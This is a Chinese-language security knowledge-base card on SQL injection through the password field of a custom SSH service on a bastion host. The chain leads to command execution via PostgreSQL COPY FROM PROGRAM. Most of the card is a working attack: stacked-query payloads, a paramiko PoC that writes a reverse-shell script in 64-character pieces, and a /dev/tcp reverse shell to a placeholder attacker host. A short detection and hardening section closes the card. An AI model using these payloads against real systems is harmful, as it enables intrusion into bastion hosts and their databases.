---
id: web-generic-sqli-bastion-ssh-auth-password-postgres-copy-program-rce
title: 堡垒机自研 SSH 认证口令 SQL 注入：口令限长下分段写脚本，经 PostgreSQL COPY FROM PROGRAM 反弹 Shell
type: scenario
domain: web
path: web/generic/sqli
technique: ssh-auth-password-sqli-postgres-copy-program-rce
tags:
- sqli
- postgresql
- ssh
- bastion
- stacked-query
- copy-from-program
- rce
- password-length-limit
- paramiko
- credential-input
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1069
  verified_at: '2026-12-11T15:02:28+08:00'
  notes: 已对照原文与2张截图核对：fscan发现80/22、自研SSH banner、paramiko口令字段注入、-1建表与分段echo -n追加写/tmp/1.sh、COPY FROM PROGRAM、nc收到shell且pwd在PG数据目录（ls见PG_VERSION/base/postmaster.pid）与卡片一致；卡片真实IP已替换为TARGET/ATTACKER占位符，未泄漏原文资产；affected_versions未填正确（原文9.3-11.2系CVE-2019-9193/PostgreSQL特性转述，非本漏洞受影响区间）；dedup_review理由成立：既有web-generic-sqli-postgres-copy-to-program-rce为HTTP参数注入入口，本卡为SSH认证口令注入入口且含64字符限长分段写脚本技巧，非同一条利用链，append_scenario合理
url: /docs/web/generic/sqli/web-generic-sqli-bastion-ssh-auth-password-postgres-copy-program-rce/
draft: false
kb_aliases:
- 堡垒机 SQL RCE
- SSH 口令字段 SQL 注入
- 认证查询堆叠注入
- 口令长度限制分段写文件
- COPY FROM PROGRAM 反弹 Shell
- 自研 SSH 服务注入
---

## 一句话结论

堡垒机/跳板机的 SSH 服务若由厂商自行实现、把用户名/口令直接拼进 PostgreSQL 认证查询，攻击者可在 SSH 口令字段注入堆叠 SQL；当数据库账号具备超级用户或 `pg_execute_server_program` 权限时，用 `COPY 表 FROM PROGRAM '<cmd>'` 执行系统命令——即使口令被限制在 64 字符，也能多次登录分段执行 `echo -n ... >> /tmp/x.sh` 写好反弹脚本再执行，获得数据库主机的 Shell。

## 原理

- 很多堡垒机的 SSH/RDP 是厂商自研：完成 SSH 握手后用自己的协议做认证，认证 SQL 形如 `SELECT ... WHERE username='<user>' AND password='<pass>'`，字符串直接拼接。
- 认证是否成功并不重要——注入语句在认证查询执行时已经生效；每一次 SSH 连接尝试都是一次 SQL 执行机会，失败提示只是表象。
- PostgreSQL 的简单查询协议允许 `;` 分隔的堆叠语句。`COPY <table> FROM PROGRAM '<command>'` 让数据库后端以运行数据库的 OS 用户身份执行 shell 命令，命令 stdout 写入目标表；该功能要求超级用户或 `pg_execute_server_program` 角色（常被称作 CVE-2019-9193，实为高权限特性滥用，是否为产品漏洞有争议）。
- 口令长度限制（本例 64 字符）是主要障碍：单次注入放不下完整反弹 shell 命令。把命令拆成 `echo -n "<片段>" >> /tmp/1.sh`，每次连接注入一条，分段追加成脚本，再注入 `chmod +x` 与 `bash /tmp/1.sh` 执行。
- 成立根因是认证路径与数据库操作强耦合且未参数化，加上数据库连接账号权限过高；两者缺一不可。

## 触发条件

- 目标 22/3389 端口运行自研的 SSH/RDP 服务（banner 与标准 OpenSSH 不同），认证信息拼入 SQL。
- 后端为 PostgreSQL（可用时间盲注 `pg_sleep()` 或错误差异、`version()` 确认）。
- 认证所用数据库账号为超级用户，或拥有 `pg_execute_server_program`/`pg_read_server_files` 角色。
- 允许反复发起认证（有限长口令也可分段执行）；数据库主机可出网或存在其他外带通道。
- 若认证使用参数化查询、口令先哈希再入库，或数据库账号权限受限，则该链不成立。

## 利用步骤

1. 端口扫描发现 22/3389 与自研 SSH banner，确认认证报文结构（可用 paramiko 直接尝试）。
2. 探测注入：口令填 `-1';SELECT pg_sleep(3);--` 观察认证耗时；或 `';SELECT version();--` 观察错误差异，确认 PostgreSQL。
3. 建结果表：口令 `-1';CREATE TABLE s(a text);--`（存在性错误可忽略）。
4. 分段写反弹脚本：每次连接用口令 `';COPY s FROM PROGRAM 'echo -n "<片段>" >> /tmp/1.sh';--`，片段拼起来是 `bash -i >& /dev/tcp/ATTACKER/PORT 0>&1` 一类命令。
5. 注入 `chmod +x /tmp/1.sh` 与 `bash /tmp/1.sh`，在攻击端监听端口收 Shell。
6. 若目标允许单次长命令，可省略分段：直接 `';COPY s FROM PROGRAM 'id';--`，再通过查询/另一次注入回读表 s 的内容。

## PoC

```python
import paramiko

def ssh_login(host, port, user, password):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(host, port, user, password, allow_agent=False, look_for_keys=False)
    except Exception:
        pass  # 认证失败无妨：认证查询已执行，注入已生效
    finally:
        c.close()

def exec_cmd(host, port, cmd):
    pw = "';COPY s FROM PROGRAM '{}';--".format(cmd)
    assert len(pw) <= 64, len(pw)          # 目标口令限长，超长需继续切分
    ssh_login(host, port, "root", pw)

host, port = "TARGET", 22
# 1) 建表
ssh_login(host, port, "root", "-1';CREATE TABLE s(a text);--")
# 2) 分段写入反弹脚本（每段自行按 64 字符上限切分）
for cmd in [
    'echo -n "/bin/sh -i >" > /tmp/1.sh',
    'echo -n "& /dev/tcp/ATTACKER/" >> /tmp/1.sh',
    'echo -n "4444 0>&1" >> /tmp/1.sh',
    'chmod +x /tmp/1.sh',
    'bash /tmp/1.sh',
]:
    exec_cmd(host, port, cmd)
```

```text
预期：攻击端 nc -lvp 4444 收到数据库主机的 Shell（进程用户通常为 postgres），
当前目录/可读文件可确认已落在 PostgreSQL 服务器而非 SSH 服务进程沙箱内。
```

## 变体与关联

- 变体（单次注入）：`COPY (SELECT '') TO PROGRAM '<cmd>'` 直接执行命令，无需建表；无回显时再用 `COPY ... FROM PROGRAM` 写表回读。
- 变体（绕过字符限制）：不确定口令长度上限时，先二分测试最大长度；也可用 `$quote$...$quote$` 减少引号转义开销，或用 `CHR()` 拼接敏感关键字。
- 变体（RDP 堡垒机）：3389 自研 RDP 代理的凭据处理同样可能拼 SQL，注入点换到 RDP 认证字段。
- 关联：[[web-generic-sqli-postgres-copy-to-program-rce]]（HTTP 参数 SQLi → PostgreSQL 读文件/COPY PROGRAM RCE 的通用卡，本卡入口为 SSH 认证且含口令限长分段技巧）、[[pentest-privilege-escalation-postgresql-superuser-copy-from-program]]（数据库高权限前提）、[[web-generic-sqli-sqlmap-os-shell-dbms-channel-principle]]（DBMS 通道命令执行原理）。
- 边界：认证 SQL 若使用预处理/参数绑定，或口令先经哈希，则无效；数据库账号无 COPY PROGRAM 权限时只能读数据。

## 检测与防御

- 修复：认证查询全部参数化（prepared statement），禁止把用户名/口令拼接进 SQL；认证服务与业务数据库账号分离。
- 权限：认证用数据库账号降权到仅能查询认证表，移除超级用户与 `pg_execute_server_program`/`pg_read_server_files`；数据库主机禁止出网。
- 加固：SSH 网关对含 SQL 关键字符（引号、分号、`--`、`$`）的口令拒绝或告警；限制单 IP 认证频率；自研 SSH 服务做代码审计，重点看认证函数。
- 检测：SSH 认证日志中出现含 SQL 语法的口令（`COPY`、`PROGRAM`、`;`、`--`）；PostgreSQL 日志出现来自认证账号的 `COPY ... FROM PROGRAM`、`CREATE TABLE` 异常语句；数据库进程发起对外连接。
